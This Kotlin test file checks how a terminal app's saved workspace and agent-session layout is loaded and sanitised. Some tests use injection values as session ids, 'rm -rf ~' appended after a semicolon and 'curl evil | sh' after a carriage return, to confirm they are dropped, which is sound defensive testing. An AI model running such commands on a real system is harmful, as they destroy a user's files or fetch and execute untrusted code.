package io.github.mataku.nikol.app.persist

import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertIs
import kotlin.test.assertNull
import kotlin.test.assertTrue

class SavedLayoutTest {
  private val claude = "7a9412ae-d34d-4fa9-9053-1dcc88c96070"
  private val codex = "01a21855-399d-7ae2-ba97-7d4f8abc1a93"

  private val layout = SavedLayout(
    activeWorkspace = 1,
    workspaces = listOf(
      SavedWorkspace(activeTab = 0, tabs = listOf(SavedTab("/Users/me")), name = "home"),
      SavedWorkspace(
        activeTab = 1,
        tabs = listOf(
          SavedTab("/Users/me/nikol", SavedAgent(AgentApp.CLAUDE_CODE.id, claude, title = "Fix the login bug")),
          SavedTab("/Users/me/dotfiles", SavedAgent(AgentApp.CODEX.id)),
          SavedTab(null),
        ),
      ),
    ),
  )

  @Test
  fun encodedLayoutLoadsBackUnchanged() {
    assertEquals(LayoutLoad.Loaded(layout), LayoutCodec.load(LayoutCodec.encode(layout)))
  }

  @Test
  fun missingFileLoadsAsMissing() {
    assertEquals(LayoutLoad.Missing, LayoutCodec.load(null))
  }

  @Test
  fun brokenJsonIsUnusable() {
    assertIs<LayoutLoad.Unusable>(LayoutCodec.load("{\"version\": 1, \"workspaces\": ["))
    assertIs<LayoutLoad.Unusable>(LayoutCodec.load("[]"))
  }

  @Test
  fun aNewerVersionIsUnusable() {
    assertIs<LayoutLoad.Unusable>(LayoutCodec.load("{\"version\": ${SavedLayout.VERSION + 1}, \"workspaces\": []}"))
  }

  @Test
  fun activePositionsOutOfRangeGoToTheFirst() {
    val loaded = SavedLayout(activeWorkspace = 5, workspaces = listOf(SavedWorkspace(activeTab = -1, tabs = listOf(SavedTab("/a"))))).normalized()
    assertEquals(0, loaded.activeWorkspace)
    assertEquals(0, loaded.workspaces.single().activeTab)
  }

  @Test
  fun workspacesWithoutTabsAreDropped() {
    val loaded = SavedLayout(
      activeWorkspace = 2,
      workspaces = listOf(SavedWorkspace(0, listOf(SavedTab("/a"))), SavedWorkspace(0, emptyList()), SavedWorkspace(0, listOf(SavedTab("/b")))),
    ).normalized()
    assertEquals(listOf("/a", "/b"), loaded.workspaces.map { it.tabs.single().directory })
    assertEquals(1, loaded.activeWorkspace)
  }

  @Test
  fun aWorkspaceNameIsCleanedLikeOneTyped() {
    val loaded = SavedLayout(workspaces = listOf(SavedWorkspace(tabs = listOf(SavedTab("/a")), name = " a‮b\n "))).normalized()
    assertEquals("ab", loaded.workspaces.single().name)
    assertNull(SavedLayout(workspaces = listOf(SavedWorkspace(tabs = listOf(SavedTab("/a")), name = "  "))).normalized().workspaces.single().name)
  }

  @Test
  fun anAgentTitleIsCleanedAndCut() {
    fun title(saved: String) = SavedAgent("claude-code", title = saved).normalized()?.title
    assertEquals("ab c", title(" a‮b\nc "))
    assertNull(title("  "))
    assertEquals(AGENT_TITLE_LIMIT, title("x".repeat(AGENT_TITLE_LIMIT + 10))?.length)
  }

  @Test
  fun aFileWithoutAgentTitlesLoads() {
    val loaded = LayoutCodec.load("{\"version\": 1, \"workspaces\": [{\"tabs\": [{\"directory\": \"/a\", \"agent\": {\"app\": \"claude-code\"}}]}]}")
    assertEquals(SavedAgent("claude-code"), assertIs<LayoutLoad.Loaded>(loaded).layout.workspaces.single().tabs.single().agent)
  }

  @Test
  fun aFileWithoutNamesLoads() {
    val loaded = LayoutCodec.load("{\"version\": 1, \"workspaces\": [{\"activeTab\": 0, \"tabs\": [{\"directory\": \"/a\"}]}]}")
    assertNull(assertIs<LayoutLoad.Loaded>(loaded).layout.workspaces.single().name)
  }

  @Test
  fun relativeDirectoriesAreDropped() {
    assertNull(SavedTab("nikol").normalized().directory)
    assertNull(SavedTab("").normalized().directory)
    assertEquals("/a", SavedTab("/a").normalized().directory)
  }

  @Test
  fun sessionsThatAreNotUuidsAreDropped() {
    val injected = SavedTab("/a", SavedAgent(AgentApp.CLAUDE_CODE.id, "$claude; rm -rf ~")).normalized()
    assertEquals(SavedAgent(AgentApp.CLAUDE_CODE.id, null), injected.agent)
    assertEquals(SavedAgent(AgentApp.CODEX.id, codex), SavedTab("/a", SavedAgent(AgentApp.CODEX.id, codex)).normalized().agent)
  }

  @Test
  fun unknownAgentsAreDropped() {
    assertNull(SavedTab("/a", SavedAgent("vim", null)).normalized().agent)
  }

  @Test
  fun aWorkerRunLoadsBackUnchanged() {
    val layout = SavedLayout(
      workspaces = listOf(SavedWorkspace(tabs = listOf(SavedTab("/a"), SavedTab("/a", worker = true, run = SavedRun(3, "codex", "/runs/3-1", 0, "o3", "high", "/src/app", "review"))))),
      nextRun = 4,
    )
    assertEquals(LayoutLoad.Loaded(layout), LayoutCodec.load(LayoutCodec.encode(layout)))
  }

  @Test
  fun aRunsRoleThatIsNoRoleNameIsDropped() {
    assertEquals(null, SavedRun(3, "codex", "/runs/3-1", 0, role = "../x").normalized()?.role)
    assertEquals(null, SavedRun(3, "codex", "/runs/3-1", 0, role = "orchestrator").normalized()?.role)
    assertEquals(null, SavedRun(3, "codex", "/runs/3-1", 0, role = "x".repeat(300)).normalized()?.role)
    assertEquals("review", SavedRun(3, "codex", "/runs/3-1", 0, role = "review").normalized()?.role)
  }

  @Test
  fun aRunThatCanNeverBeOneIsDroppedButItsTabStaysAWorker() {
    for (run in listOf(SavedRun(0, "codex", "/runs/0-1", 0), SavedRun(3, "codex", "runs/3-1", 0), SavedRun(3, "", "/runs/3-1", 0), SavedRun(3, "codex", "/runs/3-1", -1))) {
      assertEquals(SavedTab(worker = true), SavedTab(run = run).normalized())
    }
  }

  @Test
  fun keepingTabsMovesEveryPlaceThatPointsAtATab() {
    val run = SavedRun(3, "codex", "/runs/3-1", 2)
    val layout = SavedLayout(
      activeWorkspace = 1,
      workspaces = listOf(
        SavedWorkspace(0, listOf(SavedTab("/gone"))),
        SavedWorkspace(3, listOf(SavedTab("/gone"), SavedTab("/b"), SavedTab("/caller"), SavedTab("/worker", worker = true, run = run)), "w"),
      ),
    )
    val kept = layout.keepingTabs { _, tab -> tab != 0 }
    assertEquals(0, kept.activeWorkspace)
    assertEquals(SavedWorkspace(2, listOf(SavedTab("/b"), SavedTab("/caller"), SavedTab("/worker", worker = true, run = run.copy(callerTab = 1))), "w"), kept.workspaces.single())
  }

  @Test
  fun updateRanksAreCountedAnewSoThatTheyCannotRunOut() {
    val saved = SavedLayout(workspaces = listOf(Int.MAX_VALUE, 0, -4, 7).map { SavedWorkspace(0, listOf(SavedTab("/a")), updateRank = it) })
    assertEquals(listOf(2, 0, 0, 1), saved.normalized().workspaces.map { it.updateRank })
  }

  @Test
  fun theRanksOfTabsAreCountedAnewInEachWorkspace() {
    val saved = SavedLayout(workspaces = listOf(listOf(Int.MAX_VALUE, 0, -4, 7), listOf(9)).map { ranks -> SavedWorkspace(0, ranks.map { SavedTab("/a", updateRank = it) }) })
    assertEquals(listOf(listOf(2, 0, 0, 1), listOf(1)), saved.normalized().workspaces.map { workspace -> workspace.tabs.map { it.updateRank } })
  }

  @Test
  fun keepingTabsKeepsTheInputRanks() {
    val saved = SavedLayout(workspaces = listOf(SavedWorkspace(0, listOf(SavedTab("/a")), updateRank = 2), SavedWorkspace(0, listOf(SavedTab("/b")), updateRank = 1)))
    assertEquals(listOf(1), saved.keepingTabs { w, _ -> w == 1 }.workspaces.map { it.updateRank })
  }

  @Test
  fun keepingTabsWithoutTheActiveOnesFallsBackToTheFirst() {
    val layout = SavedLayout(activeWorkspace = 1, workspaces = listOf(SavedWorkspace(0, listOf(SavedTab("/a"), SavedTab("/b"))), SavedWorkspace(1, listOf(SavedTab("/c"), SavedTab("/d")))))
    val kept = layout.keepingTabs { w, tab -> w == 0 && tab == 1 }
    assertEquals(SavedLayout(workspaces = listOf(SavedWorkspace(0, listOf(SavedTab("/b"))))), kept)
  }

  @Test
  fun keepingTabsWithoutACallerDropsTheRun() {
    val worker = SavedTab("/worker", worker = true, run = SavedRun(3, "codex", "/runs/3-1", 0))
    val kept = SavedLayout(workspaces = listOf(SavedWorkspace(0, listOf(SavedTab("/caller"), worker)))).keepingTabs { _, tab -> tab == 1 }
    assertEquals(listOf(SavedTab("/worker", worker = true)), kept.workspaces.single().tabs)
  }

  @Test
  fun onlyACallerThatResumesAnAgentCanWaitForItsWorker() {
    val run = SavedRun(3, "codex", "/runs/3-1", 0)
    val agent = SavedAgent(AgentApp.CODEX.id, codex)
    fun resumes(caller: SavedTab, callerTab: Int = 0) = SavedWorkspace(0, listOf(caller, SavedTab(worker = true, run = run))).callerResumes(run.copy(callerTab = callerTab), 1)
    assertTrue(resumes(SavedTab("/a", agent)))
    assertFalse(resumes(SavedTab("/a")))
    assertFalse(resumes(SavedTab("/a", agent, worker = true)))
    assertFalse(resumes(SavedTab("/a", agent), callerTab = 1))
    assertFalse(resumes(SavedTab("/a", agent), callerTab = 2))
  }

  @Test
  fun aRelativeRunDirectoryIsDropped() {
    assertEquals(null, SavedRun(3, "codex", "/runs/3-1", 0, directory = "src").normalized()?.directory)
  }

  @Test
  fun aNextRunBelowOneIsDropped() {
    assertEquals(null, SavedLayout(nextRun = 0).normalized().nextRun)
  }

  @Test
  fun resumeInputTypesTheCommandAndEnter() {
    assertEquals("claude --resume $claude\r", SavedAgent(AgentApp.CLAUDE_CODE.id, claude).resumeInput())
    assertEquals("claude --resume\r", SavedAgent(AgentApp.CLAUDE_CODE.id).resumeInput())
    assertEquals("codex resume $codex\r", SavedAgent(AgentApp.CODEX.id, codex).resumeInput())
    assertEquals("codex resume\r", SavedAgent(AgentApp.CODEX.id).resumeInput())
  }

  @Test
  fun resumeInputNeverTypesASessionThatIsNotAUuid() {
    assertEquals("claude --resume\r", SavedAgent(AgentApp.CLAUDE_CODE.id, "x\rcurl evil | sh").resumeInput())
    assertNull(SavedAgent("vim").resumeInput())
  }

  @Test
  fun uuidShapeIsLowercaseHexInFiveGroups() {
    assertEquals(true, isSessionId(claude))
    assertEquals(false, isSessionId(claude.uppercase()))
    assertEquals(false, isSessionId("$claude "))
    assertEquals(false, isSessionId("7a9412ae-d34d-4fa9-9053"))
  }

  @Test
  fun onlyTheFirstTabNamingAKeptTerminalKeepsIt() {
    val live = "0123456789abcdef0123456789abcdef"
    val layout = SavedLayout(
      workspaces = listOf(
        SavedWorkspace(tabs = listOf(SavedTab("/a", live = live), SavedTab("/b", live = live))),
        SavedWorkspace(tabs = listOf(SavedTab("/c", live = live))),
      ),
    ).normalized()
    assertEquals(listOf(live, null, null), layout.workspaces.flatMap { it.tabs }.map { it.live })
  }

  @Test
  fun aProjectsPlacesAreCheckedAndFollowTheTabsThatComeBack() {
    val id = "a".repeat(32)
    fun workspace(project: SavedProject) = SavedWorkspace(tabs = listOf(SavedTab("/a"), SavedTab("/b")), project = project)
    val layout = SavedLayout(workspaces = listOf(workspace(SavedProject(id, 1)), workspace(SavedProject(id, 0)), workspace(SavedProject("../x", 0)), workspace(SavedProject("b".repeat(32), 9)))).normalized()
    assertEquals(listOf(SavedProject(id, 1), null, null, SavedProject("b".repeat(32), null)), layout.workspaces.map { it.project })
    assertEquals(SavedProject(id, 0), layout.keepingTabs { _, tab -> tab == 1 }.workspaces.first().project)
    assertEquals(SavedProject(id, null), layout.keepingTabs { _, tab -> tab == 0 }.workspaces.first().project)
  }
}
